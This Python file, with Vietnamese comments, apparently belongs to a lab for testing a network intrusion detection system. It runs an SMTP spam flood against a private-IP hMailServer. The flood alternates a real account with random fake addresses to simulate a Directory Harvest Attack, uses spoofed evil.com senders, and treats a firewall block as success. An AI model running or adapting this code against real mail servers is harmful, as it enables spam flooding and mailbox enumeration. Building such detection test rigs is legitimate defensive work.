# attack_scripts/smtp_spam.py
import random
import smtplib
import socket
import threading
import time
from typing import Dict

spam_state: Dict = {
    "is_running": False,
    "target_ip": "",
    "valid_emails_sent": 0,
    "invalid_emails_sent": 0,
    "total_attempts": 0,
    "status_message": "Sẵn sàng",
    "blocked_by_firewall": False,
}

_stop_event = threading.Event()
_state_lock = threading.Lock()

CONNECT_TIMEOUT = 1.5  # giây — timeout cho mỗi kết nối SMTP


def _set_state(**kwargs) -> None:
    with _state_lock:
        spam_state.update(kwargs)


def _smtp_spam_worker(server_ip: str, port: int, valid_email: str, delay: float) -> None:
    """Luồng chạy ngầm bắn xen kẽ 2 trường hợp:
    - Lượt lẻ  -> `valid_email` (vd. user01@company.local, đã có sẵn trên server):
      mô phỏng Spam Mail / SMTP Abuse thật (nhiều MAIL FROM liên tục tới 1 tài khoản tồn tại).
    - Lượt chẵn -> email ảo ngẫu nhiên không tồn tại:
      mô phỏng Directory Harvest Attack (dò tài khoản), kích hoạt lỗi 550 User unknown.
    """
    _set_state(
        is_running=True,
        target_ip=server_ip,
        valid_emails_sent=0,
        invalid_emails_sent=0,
        total_attempts=0,
        status_message=f"Đang kích hoạt Spam Mail / DHA tới {server_ip}:{port}...",
        blocked_by_firewall=False,
    )

    interval = max(0.0, float(delay))
    next_tick = time.perf_counter()
    count = 0
    blocked = False

    while not _stop_event.is_set():
        count += 1
        _set_state(total_attempts=count)

        is_valid_target = (count % 2 == 1)
        if is_valid_target:
            receiver = valid_email
        else:
            random_id = random.randint(1000, 99999)
            receiver = f"fake_user_{random_id}_{count}@company.local"

        sender = f"spammer_{random.randint(1, 500)}@evil.com"
        subject = f"Spam Mail Test #{count}"
        message = (
            f"From: {sender}\r\n"
            f"To: {receiver}\r\n"
            f"Subject: {subject}\r\n\r\n"
            f"Noi dung thu rac tu kich ban kiem thu Hybrid NIDS (Luot {count})."
        )

        try:
            # Kết nối tới dịch vụ SMTP của hMailServer (Tiên) — cổng 25, không mã hóa
            server = smtplib.SMTP(server_ip, port, timeout=CONNECT_TIMEOUT)
            server.sendmail(sender, receiver, message)
            server.quit()

            if is_valid_target:
                with _state_lock:
                    spam_state["valid_emails_sent"] += 1
                msg = f"Lượt {count}: Đã bắn mail rác tới tài khoản thật ({receiver})"
            else:
                # Trường hợp hiếm: server không trả 550 mà vẫn nhận (relay mở) -> vẫn tính là đã gửi
                with _state_lock:
                    spam_state["invalid_emails_sent"] += 1
                msg = f"Lượt {count}: Server CHẤP NHẬN thư tới địa chỉ ảo ({receiver}) — kiểm tra cấu hình relay."
            print(f"[+] {msg}")
            _set_state(status_message=msg)

        except smtplib.SMTPRecipientsRefused:
            # hMailServer còn sống, chỉ từ chối địa chỉ nhận -> đúng kịch bản DHA, sinh lỗi 550 User unknown.
            with _state_lock:
                spam_state["invalid_emails_sent"] += 1
            msg = f"Lượt {count}: Bắn tới {receiver} -> Server trả về lỗi 550 User unknown"
            print(f"[!] {msg}")
            _set_state(status_message=msg)

        except (socket.timeout, ConnectionRefusedError, OSError):
            # Không còn bắt tay được nữa -> Windows Firewall của Tiên đã khóa IP.
            blocked = True
            msg = f"THÀNH CÔNG! Kết nối SMTP bị Firewall chặn tại lượt thứ {count}."
            print(f"[✔] {msg}")
            _set_state(blocked_by_firewall=True, status_message=msg)
            break

        except smtplib.SMTPException as e:
            msg = f"Lỗi giao thức SMTP ở lượt {count}: {e}"
            print(f"[-] {msg}")
            _set_state(status_message=msg)
            break

        except Exception as e:
            msg = f"Kết nối bị ngắt đột ngột tại lượt {count}: {e}"
            print(f"[-] {msg}")
            _set_state(status_message=msg)
            break

        # Bù trừ thời gian socket đã tốn để giữ đúng nhịp `delay` thay vì sleep cố định
        next_tick += interval
        sleep_for = next_tick - time.perf_counter()
        if sleep_for > 0:
            time.sleep(sleep_for)
        else:
            next_tick = time.perf_counter()

    if _stop_event.is_set() and not blocked:
        _set_state(status_message=f"Đã dừng giả lập Spam Mail theo lệnh Admin (Tổng: {count} lượt).")

    _set_state(is_running=False)


def start_smtp_spam_simulation(
    server_ip: str = "192.168.31.121",
    port: int = 25,
    valid_email: str = "user01@company.local",
    delay: float = 0.25,
) -> Dict:
    """Backend FastAPI gọi khi Frontend (Attack Lab) bấm nút Bắt đầu Spam."""
    if spam_state["is_running"]:
        return {"status": "warning", "message": "Kịch bản Spam Mail đang chạy rồi!"}

    _stop_event.clear()
    thread = threading.Thread(
        target=_smtp_spam_worker,
        args=(server_ip, port, valid_email, delay),
        daemon=True,
        name="SmtpSpamWorker",
    )
    thread.start()
    return {
        "status": "started",
        "message": f"Đã kích hoạt Spam Mail (xen kẽ {valid_email} & email ảo) vào {server_ip}:{port}",
    }


def stop_smtp_spam_simulation() -> Dict:
    """Backend FastAPI gọi khi Frontend bấm nút Dừng."""
    if not spam_state["is_running"]:
        return {"status": "idle", "message": "Không có tiến trình Spam Mail nào đang chạy."}
    _stop_event.set()
    return {"status": "stopping", "message": "Đang gửi tín hiệu dừng Spam Mail..."}


def get_smtp_spam_status() -> Dict:
    """Trả về snapshot thống kê số mail thật / mail ảo đã gửi cho Frontend."""
    with _state_lock:
        return dict(spam_state)


# Vẫn hỗ trợ chạy độc lập trực tiếp từ Terminal nếu cần
if __name__ == "__main__":
    print("[!] Chạy độc lập script Spam Mail (Nhấn Ctrl+C để dừng)...")
    try:
        _smtp_spam_worker("192.168.31.121", 25, "user01@company.local", delay=0.25)
    except KeyboardInterrupt:
        _stop_event.set()
        print("\n[*] Đã dừng thủ công.")
